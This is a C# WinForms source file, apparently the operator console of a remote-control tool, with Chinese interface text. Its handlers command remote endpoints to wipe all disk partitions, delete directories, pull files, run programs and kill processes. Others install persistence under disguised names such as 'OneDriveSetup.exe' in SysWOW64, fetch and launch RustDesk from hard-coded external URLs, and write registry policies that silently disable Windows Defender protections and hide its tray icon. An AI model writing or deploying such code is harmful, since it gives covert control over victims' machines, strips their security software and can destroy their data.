                        AppendLog($"[{capturedHost.HostName}] [目录传输] 请求目录: {capturedPath}  taskId={dirTaskId}");

                        string payload = capturedPath + "|" + dirTaskId;
                        SendCmdToHost(capturedHost, CMD_REQUEST_DIR, Encoding.UTF8.GetBytes(payload));

                        // ★ 同步等待本次目录传完再传下一个
                        WaitAndRecvDirWithTaskId(capturedHost, dirTaskId);
                    }
                });
                t.IsBackground = true;
                t.Start();
            }
        }

        private void 删除目录ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selectedDirs = _contextMenuNodes
                .Where(f => f != null && f.IsDirectory && !string.IsNullOrEmpty(f.FullPath))
                .ToList();
            if (selectedDirs.Count == 0)
            { AppendLog("请在目录树中选择至少一个目录"); return; }
            if (_browsingHost?.Client?.Connected != true)
            { AppendLog("请先获取被控端目录"); return; }

            foreach (var fn in selectedDirs)
            {
                AppendLog($"[{_browsingHost.HostName}] 已发送删除目录指令: {fn.FullPath}");
                SendCmdToHost(_browsingHost, CMD_DELETE_PATH, Encoding.UTF8.GetBytes(fn.FullPath));
                string parentPath = Path.GetDirectoryName(fn.FullPath);
                if (parentPath != null && _dirCache.ContainsKey(parentPath))
                {
                    _dirCache[parentPath].RemoveAll(n => string.Equals(
                        n.FullPath, fn.FullPath, StringComparison.OrdinalIgnoreCase));
                    _dirCache.Remove(fn.FullPath);
                    foreach (var obj in treeListView1.Objects)
                        if (RefreshNodeRecursive(obj as FileNode, parentPath)) break;
                }
            }
        }

        private void 传输文件到本地ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selectedNodes = _contextMenuNodes;
            if (selectedNodes == null || selectedNodes.Count == 0)
            { AppendLog("请在目录树中选择文件或目录"); return; }

            var selectedHosts = objectListView.SelectedObjects;
            if (selectedHosts == null || selectedHosts.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            foreach (var hostObj in selectedHosts)
            {
                HostInfo host = hostObj as HostInfo;
                if (host == null || host.Client == null || !host.Client.Connected)
                {
                    AppendLog($"[{host?.HostName ?? "未知"}] 未连接，跳过");
                    continue;
                }

                foreach (var fn in selectedNodes)
                {
                    if (fn == null || string.IsNullOrEmpty(fn.FullPath)) continue;

                    if (fn.IsDirectory)
                    {
                        string dirTaskId = Guid.NewGuid().ToString("N").Substring(0, 16);
                        HostInfo capturedHost = host;
                        string capturedPath = fn.FullPath;

                        AppendLog($"[{capturedHost.HostName}] [目录传输] 请求目录: {capturedPath}  taskId={dirTaskId}");

                        string payload = capturedPath + "|" + dirTaskId;
                        SendCmdToHost(capturedHost, CMD_REQUEST_DIR, Encoding.UTF8.GetBytes(payload));

                        Thread t = new Thread(() => WaitAndRecvDirWithTaskId(capturedHost, dirTaskId));
                        t.IsBackground = true;
                        t.Start();
                    }
                    else
                    {
                        string fname = Path.GetFileName(fn.FullPath);
                        string partPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, fname + ".part");
                        long resumeOffset = File.Exists(partPath) ? new FileInfo(partPath).Length : 0;

                        if (resumeOffset > 0)
                            AppendLog($"[{host.HostName}] [文件请求] 续传: {fname}  已有: {FormatSize(resumeOffset)}");
                        else
                            AppendLog($"[{host.HostName}] [文件请求] 请求: {fn.FullPath}");

                        RequestFileFromAgent(host, fn.FullPath, resumeOffset);
                    }
                }
            }
        }

        private void contextMenuStrip1_Opening(object sender, System.ComponentModel.CancelEventArgs e)
        {
            if (treeListView1.Items.Count == 0 || treeListView1.SelectedObjects.Count == 0)
            {
                e.Cancel = true;
                return;
            }
            _contextMenuNode = treeListView1.SelectedObject as FileNode;
            _contextMenuNodes = treeListView1.SelectedObjects
                .Cast<object>()
                .Select(o => o as FileNode)
                .Where(f => f != null)
                .ToList();
        }

        //private void 删除指定目录ToolStripMenuItem_Click(object sender, EventArgs e)
        //{
        //    var selected = objectListView.SelectedObjects;
        //    if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

        //    string dirName = Microsoft.VisualBasic.Interaction.InputBox(
        //        "请输入要删除的目录名（仅目录名，不含路径）：\n例如：win_pe",
        //        "删除所有盘指定目录", "");
        //    if (string.IsNullOrWhiteSpace(dirName)) return;

        //    // 安全检查：防止误输入根目录或绝对路径
        //    if (dirName.Contains("\\") || dirName.Contains("/") ||
        //        dirName.Contains(":") || dirName.Trim() == ".")
        //    {
        //        AppendLog("目录名不合法，请只输入目录名，不要包含路径分隔符");
        //        return;
        //    }

        //    string names = string.Join("、", selected.Cast<HostInfo>()
        //        .Where(h => h != null).Select(h => h.HostName));
        //    var confirm = MessageBox.Show(
        //        $"确定要在以下被控端的所有盘符根目录下删除目录 [{dirName}]？\n\n目标主机：{names}",
        //        "确认删除", MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
        //    if (confirm != DialogResult.Yes) return;

        //    foreach (var obj in selected)
        //    {
        //        HostInfo host = obj as HostInfo;
        //        if (host == null) continue;
        //        AppendLog($"[{host.HostName}] 已发送删除所有盘 [{dirName}] 目录指令");
        //        SendCmdToHost(host, CMD_DEL_DIR_ALL, Encoding.UTF8.GetBytes(dirName));
        //    }
        //}

        private void 一键重建硬盘ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            string names = string.Join("、", selected.Cast<HostInfo>()
                .Where(h => h != null).Select(h => h.HostName));
            var confirm = MessageBox.Show(
                $"警告：此操作将删除以下被控端所有物理磁盘的全部分区！\n数据将无法恢复！\n\n目标主机：{names}\n\n确认执行？",
                "危险操作确认", MessageBoxButtons.YesNo, MessageBoxIcon.Error);
            if (confirm != DialogResult.Yes) return;

            // 二次确认
            var confirm2 = MessageBox.Show(
                "再次确认：将清除所有磁盘分区，操作不可撤销，是否继续？",
                "最终确认", MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
            if (confirm2 != DialogResult.Yes) return;

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送一键重建硬盘指令（删除所有分区）");
                SendCmdToHost(host, CMD_FORMAT_DISKS, new byte[0]);
            }
        }
        private void CleanupZombieConnections()
        {
            Action action = () =>
            {
                bool changed = false;
                foreach (var host in _hostList)
                {
                    if (host.Client != null && !host.Client.Connected && !host.IsConnecting)
                    {
                        try { host.Client.Close(); } catch { }
                        host.Client = null;
                        host.IsConnecting = false;
                        changed = true;
                    }
                }
                if (changed) objectListView.RefreshObjects(_hostList);
            };

            if (objectListView.InvokeRequired)
                objectListView.Invoke(action);
            else
                action();
        }
        private void ConnectToAgent(HostInfo host, Action onConnected = null)
        {
            if (host.Client != null && host.Client.Connected)
            {
                onConnected?.Invoke();
                return;
            }

            if (host.Client != null)
            {
                try { host.Client.Close(); } catch { }
                host.Client = null;
            }

            int myGen;
            lock (host)
            {
                if (host.IsConnecting) return;
                host.IsConnecting = true;
                myGen = ++host.ConnGeneration;
            }

            Thread t = new Thread(() =>
            {
                // ★ 单次尝试：不在这里重试。失败就收工清标志，名单轮询
                // （2秒一轮）会一直重新拉起——重试只留轮询这一层，
                // 状态只随实况翻转，日志也不再被重试刷屏
                try
                {
                    TcpClient client = new TcpClient();

                    client.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.KeepAlive, true);
                    byte[] keepAliveValues = new byte[12];
                    BitConverter.GetBytes(1u).CopyTo(keepAliveValues, 0);
                    BitConverter.GetBytes(5000u).CopyTo(keepAliveValues, 4);
                    BitConverter.GetBytes(2000u).CopyTo(keepAliveValues, 8);
                    client.Client.IOControl(IOControlCode.KeepAliveValues, keepAliveValues, null);

                    client.Connect(RELAY_IP, CMD_PORT);
                    client.SendTimeout = 10000; // ★ 发送超时（C11）：防假死连接把发送永久挂住
                    NetworkStream stream = client.GetStream();

                    byte[] idBytes = Encoding.UTF8.GetBytes(host.UniqueId);
                    SendPacketDirect(stream, CMD_CTRL_HELLO, idBytes);

                    client.ReceiveTimeout = 5000;
                    uint pairCmd; byte[] pairData;
                    if (!RecvPacket(stream, out pairCmd, out pairData) || pairCmd != CMD_PAIR_OK)
                    {
                        try { client.Close(); } catch { }
                        throw new Exception("服务器未确认配对");
                    }

                    // ★ 赋值前先比代次：本次尝试若已被更新的连接作废
                    // （如用户双击重连），关掉自己这条，不许顶掉新连接；
                    // 配对成功即清 IsConnecting，它只表示"正在建立"
                    lock (host)
                    {
                        if (myGen != host.ConnGeneration)
                        {
                            try { client.Close(); } catch { }
                            return;
                        }
                        host.Client = client;
                        host.IsConnecting = false;
                        host.LastRecvUtc = DateTime.UtcNow;
                    }

                    // ★ 配对成功先不算上线：接收超时设3秒，进RecvLoop等首包
                    // 确认（心跳1秒一包，真连接必到）；无包的夭折配对由
                    // RecvLoop静默清理。在线状态和上线日志都挪到首包确认处
                    // 老版本兼容的主机首包窗放宽到15秒（老心跳10秒一包）
                    client.ReceiveTimeout = host.LegacyMode ? LEGACY_HB_TIMEOUT_SEC * 1000 : 3000;
                    RecvLoop(client, host, onConnected);
                }
                catch (Exception)
                {
                    // 配对未成功不打日志：轮询会一直在后台重试，状态看列表即可
                }
                finally
                {
                    // ★ 只有代次还是本次时才清标志，旧线程不得清掉新连接尝试的标志
                    lock (host)
                    {
                        if (host.ConnGeneration == myGen)
                            host.IsConnecting = false;
                    }
                }
            });
            t.IsBackground = true;
            t.Start();
        }

        private void objectListView_DoubleClick(object sender, EventArgs e)
        {
            //双击清空离线数据

            HostInfo host = objectListView.SelectedObject as HostInfo;
            if (host == null)
            {
                return;
            }
            // ★ 双击重连：作废旧连接，立刻发起一次新的配对
            // 作废靠代次递增——旧连接线程退出/收尾时发现代次过期就不再触碰
            // 本机状态，不再需要原先 Sleep(150)+强清 IsConnecting 的撬锁做法
            lock (host)
            {
                host.ConnGeneration++;
                host.IsConnecting = false;
            }

            try { host.Client?.Close(); } catch { }
            host.Client = null;

            ConnectToAgent(host);
        }

        private void 一键添加开机启动ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送添加开机启动指令");
                SendCmdToHost(host, CMD_ADD_STARTUP, new byte[0]);
            }
        }

        private void 一键卸载开机启动ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            var confirm = MessageBox.Show(
                $"确定要为选中的 {selected.Count} 台被控端删除开机启动项？",
                "确认", MessageBoxButtons.YesNo, MessageBoxIcon.Question);
            if (confirm != DialogResult.Yes) return;

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送卸载开机启动指令");
                SendCmdToHost(host, CMD_DEL_STARTUP, new byte[0]);
            }
        }

        private void 运行程序ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            string input = Microsoft.VisualBasic.Interaction.InputBox(
                "请输入要运行的程序路径（可附加参数）：\n" +
                "例如：C:\\setup.exe /S\n" +
                "或：\"C:\\Program Files\\app.exe\" /silent",
                "运行程序", "");
            if (string.IsNullOrWhiteSpace(input)) return;

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送运行程序指令: {input}");
                SendCmdToHost(host, CMD_RUN_PROGRAM,
                    Encoding.UTF8.GetBytes(input));
            }
        }

        private void 结束进程ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }
            string input = Microsoft.VisualBasic.Interaction.InputBox(
                "请输入要结束的进程名，多个用逗号分隔，支持通配符：\n" +
                "例如：notepad.exe\n" +
                "例如：360*.exe, QQ.exe, 微信.exe",
                "结束进程", "OneDriveSetup.exe");
            if (string.IsNullOrWhiteSpace(input)) return;
            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送结束进程指令: {input}，并移除被控端");
                SendCmdToHost(host, CMD_KILL_PROCESS,
                    Encoding.UTF8.GetBytes(input));

                // ★ 发送结束进程指令后直接删除被控端
                //try { host.Client?.Close(); } catch { }
                //_hostList.Remove(host);
            }
            objectListView.SetObjects(_hostList);
        }

        private void 打开ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            if (!(_browsingHost?.Client?.Connected == true))
            {
                AppendLog("请先获取被控端目录");
                return;
            }

            if (!(treeListView1.SelectedObject is FileNode fn) || string.IsNullOrEmpty(fn.FullPath))
            {
                AppendLog("未选中任何节点");
                return;
            }

            AppendLog($"[{_browsingHost.HostName}] 已发送打开指令: {fn.FullPath}");
            SendCmdToHost(_browsingHost, CMD_RUN_PROGRAM, Encoding.UTF8.GetBytes(fn.FullPath));
        }

        private void 一键添加完整版启动项ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            using (var form = new FullStartupForm())
            {
                if (form.ShowDialog(this) != DialogResult.OK) return;
                string input = form.ResultInput;
                if (string.IsNullOrWhiteSpace(input)) return;

                // ★ URL模式：savePath传空，被控端下载到临时目录
                // 被控端DONE_NORUN分支检测文件名后自动复制到各系统盘并写注册表
                // 文件名固定为"Windows PC Manager.exe"，被控端用此名检测触发条件
                bool isUrl = input.StartsWith("http://", StringComparison.OrdinalIgnoreCase)
                          || input.StartsWith("https://", StringComparison.OrdinalIgnoreCase);

                if (isUrl)
                {
                    // ★ savePath传空，被控端下载到临时目录
                    // URL中的文件名必须是"Windows PC Manager.exe"（或包含此名）
                    // 被控端下载后自动检测文件名触发复制+注册表逻辑
                    string payload = "\n" + input;
                    foreach (var obj in selected)
                    {
                        HostInfo host = obj as HostInfo;
                        if (host == null) continue;
                        AppendLog($"[{host.HostName}] 正在下载完整被控端，下载完成后自动添加启动项...");
                        // ★ 只发下载指令，注册表写入由DONE_NORUN回报自动触发
                        lock (_pendingStartupHosts)
                            _pendingStartupHosts.Add(host.UniqueId);
                        SendCmdToHost(host, CMD_DOWNLOAD_EX, System.Text.Encoding.UTF8.GetBytes(payload));
                    }
                }
                else
                {
                    if (!File.Exists(input))
                    { AppendLog("文件不存在: " + input); return; }

                    long fileSize = new FileInfo(input).Length;
                    int waitMs = (int)Math.Max(5000, fileSize / (1024 * 1024) * 1000 + 3000);

                    foreach (var obj in selected)
                    {
                        HostInfo host = obj as HostInfo;
                        if (host == null) continue;
                        AppendLog($"[{host.HostName}] 正在传输本地被控端并添加启动项...");

                        // ★ 传到被控端临时目录，文件名固定为"Windows PC Manager.exe"
                        // 传完后发 CMD_ADD_STARTUP，被控端用 selfPath（传入文件路径）复制到各系统盘
                        // 但本地文件模式走的是CMD_ADD_STARTUP，ModifyStartup用selfPath=自身路径
                        // 所以本地文件模式：传文件到固定路径，再发CMD_ADD_STARTUP_NOREG
                        // 被控端CMD_ADD_STARTUP_NOREG → ModifyStartup(copyFile=false) → 只写注册表
                        // ★ 但此时文件还没复制到各系统盘！
                        //
                        // 正确方案：传文件到临时目录，发 CMD_ADD_STARTUP（copyFile=true）
                        // ModifyStartup(copyFile=true, sourceFilePath=接收到的文件路径)
                        // 所以需要在CMD_SEND_FILE完成后被控端知道源文件路径
                        //
                        // 最简方案：保持原有"传文件到目标路径+发NOREG"的逻辑不变
                        // 但每个系统盘都需要一份文件，这个方案只能处理一个盘
                        //
                        // ★ 实际可行方案：传文件到临时路径，发新指令让被控端自己复制分发
                        // 新指令 = CMD_ADD_STARTUP，但先传文件到临时目录

                        // 保持现有逻辑：传文件到第一个系统盘（C盘SysWOW64），再发NOREG写注册表
                        // 多系统盘场景暂不处理（PE下多系统盘本地文件模式较少见）
                        SendFileToBgentToHost(input, host, "C:\\Windows\\SysWOW64\\OneDriveSetup.exe");

                        HostInfo capturedHost = host;
                        System.Threading.ThreadPool.QueueUserWorkItem(_ =>
                        {
                            System.Threading.Thread.Sleep(waitMs);
                            AppendLog($"[{capturedHost.HostName}] 传输完成，已发送添加开机启动指令（仅注册表）");
                            SendCmdToHost(capturedHost, CMD_ADD_STARTUP_NOREG, new byte[0]);
                        });
                    }
                }
            }
        }

        private void 删除被控端ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                try { host.Client?.Close(); } catch { }
                _hostList.Remove(host);
            }
            objectListView.SetObjects(_hostList);
        }

        private void 一键获取开机启动项ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0)
            { AppendLog("请先选择被控端"); return; }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;

                AppendLog($"[{host.HostName}] 已发送获取启动项列表指令");
                SendCmdToHost(host, CMD_GET_STARTUP_LIST, new byte[0]);

                AppendLog($"[{host.HostName}] 已发送获取软件列表指令");
                SendCmdToHost(host, CMD_GET_INSTALLED, new byte[0]);
            }
        }

        private void treeListView1_MouseDown(object sender, MouseEventArgs e)
        {
            if (e.Button == MouseButtons.Right)
            {
                _contextMenuNode = treeListView1.SelectedObject as FileNode;
                _contextMenuNodes = treeListView1.SelectedObjects
                    .Cast<object>()
                    .Select(o => o as FileNode)
                    .Where(f => f != null)
                    .ToList();
            }
        }

        private void button1_Click(object sender, EventArgs e)
        {
            richTextBoxPlus1.Clear();
        }

        private void 下载rustdeskToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // ★ 换成你自己服务器上真实的 RustDesk 直链
            string rustDeskUrl = "https://1814652220.cdn.123clouddisk.com/1814652220/wenjian5/rustdesk.exe";
            string payload = "USER_DESKTOP\n" + rustDeskUrl + " !";
            byte[] data = Encoding.UTF8.GetBytes(payload);

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 开始下载 RustDesk 并自动打开...");
                SendCmdToHost(host, CMD_DOWNLOAD_RUSTDESK, data);
            }
        }

        private void 结束rustdeskToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送结束 RustDesk 指令");
                SendCmdToHost(host, CMD_KILL_RUSTDESK, new byte[0]);
            }
        }

        private void 打开rustdeskToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 已发送打开 RustDesk 指令");
                SendCmdToHost(host, CMD_OPEN_RUSTDESK, new byte[0]);
            }
        }

        private void 下载rustdesk蓝奏云ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            // ★ 换成你自己服务器上真实的 RustDesk 直链
            string rustDeskUrl = "http://103.52.153.5:5244/d/%E6%88%91%E7%9A%84%E8%93%9D%E5%A5%8F%E4%BA%91%E4%BC%98%E4%BA%AB%E7%89%88%E4%BA%91%E7%9B%98/wenjian/rustdesk.exe";
            string payload = "USER_DESKTOP\n" + rustDeskUrl + " !";
            byte[] data = Encoding.UTF8.GetBytes(payload);

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                AppendLog($"[{host.HostName}] 开始下载 RustDesk 并自动打开...");
                SendCmdToHost(host, CMD_DOWNLOAD_RUSTDESK, data);
            }
        }

        private void 测试注册表ToolStripMenuItem_Click(object sender, EventArgs e)
        {
            var selected = objectListView.SelectedObjects;
            if (selected == null || selected.Count == 0) { AppendLog("请先选择被控端"); return; }

            var regOps = new[]
            {
                // 主开关
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\nDisableAntiSpyware\nREG_DWORD\n1\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\nDisableAntiVirus\nREG_DWORD\n1\nWRITE",
                // 实时保护
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Real-Time Protection\nDisableRealtimeMonitoring\nREG_DWORD\n1\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Real-Time Protection\nDisableBehaviorMonitoring\nREG_DWORD\n1\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Real-Time Protection\nDisableOnAccessProtection\nREG_DWORD\n1\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Real-Time Protection\nDisableScanOnRealtimeEnable\nREG_DWORD\n1\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Real-Time Protection\nDisableIOAVProtection\nREG_DWORD\n1\nWRITE",
                // 云保护
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Spynet\nSpynetReporting\nREG_DWORD\n0\nWRITE",
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Spynet\nSubmitSamplesConsent\nREG_DWORD\n2\nWRITE",
                // 计划扫描
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\Scan\nDisableScheduledScanning\nREG_DWORD\n1\nWRITE",
                // 通知
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender\\UX Configuration\nNotification_Suppress\nREG_DWORD\n1\nWRITE",
                // 隐藏任务栏图标
                "SOFTWARE\nPolicies\\Microsoft\\Windows Defender Security Center\\Systray\nHideSystray\nREG_DWORD\n1\nWRITE",
            };

            // ★ 拼成一条批量payload，用\n\n分隔，只发一次
            string batchPayload = string.Join("\n\n", regOps);

            foreach (var obj in selected)
            {
                HostInfo host = obj as HostInfo;
                if (host == null) continue;
                SendCmdToHost(host, CMD_REG_WRITE_AUTO, Encoding.UTF8.GetBytes(batchPayload));
                AppendLog($"[{host.HostName}] 已发送关闭Defender指令（共{regOps.Length}条）");
            }
        }
    }
}